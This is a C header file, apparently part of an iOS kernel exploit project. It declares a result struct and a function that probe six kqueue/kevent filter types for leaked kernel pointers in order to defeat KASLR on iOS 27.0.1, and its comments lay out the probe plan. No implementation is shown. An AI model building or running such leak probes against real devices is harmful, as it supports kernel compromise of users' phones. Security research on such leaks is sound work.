#ifndef KQUEUE_LEAK_H
#define KQUEUE_LEAK_H

#include <stdint.h>
#include <stdbool.h>

// KASLR defeat via kqueue/kevent information leaks
//
// iOS 27.0.1 has patched the classic info leaks (mach_port_kobject,
// task_info, IORegistry), but the kevent subsystem is complex and
// handles many filter types, each with its own ext[]/data fields
// that may return kernel-derived values.
//
// Probes:
//   1. EVFILT_MACHPORT — register on Mach port, check ext[0..3]
//   2. EVFILT_PROC — fork/exec monitor, check data/udata fields
//   3. EVFILT_TIMER — timer internals may leak kqueue knote addr
//   4. EVFILT_READ on pipe — kernel pipe buffer metadata
//   5. EVFILT_VNODE — vnode monitoring, vnode address leak
//   6. IOKit notification port — async notification messages
//
// Each probe checks ALL returned fields against is_kernel_ptr().

#define KQ_LEAK_LOG_SIZE  8192

typedef struct {
    bool     kaslr_defeated;
    uint64_t kernel_slide;
    uint64_t kernel_base;
    uint64_t leaked_ptr;
    char     source[64];

    int  probes_tried;
    int  probes_with_data;

    int  logbuf_len;
    char logbuf[KQ_LEAK_LOG_SIZE];
} kqueue_leak_result_t;

// Run all kqueue/kevent-based KASLR probes.
// Returns the kernel slide, or 0 on failure.
uint64_t kaslr_probe_kqueue(kqueue_leak_result_t *result);

#endif
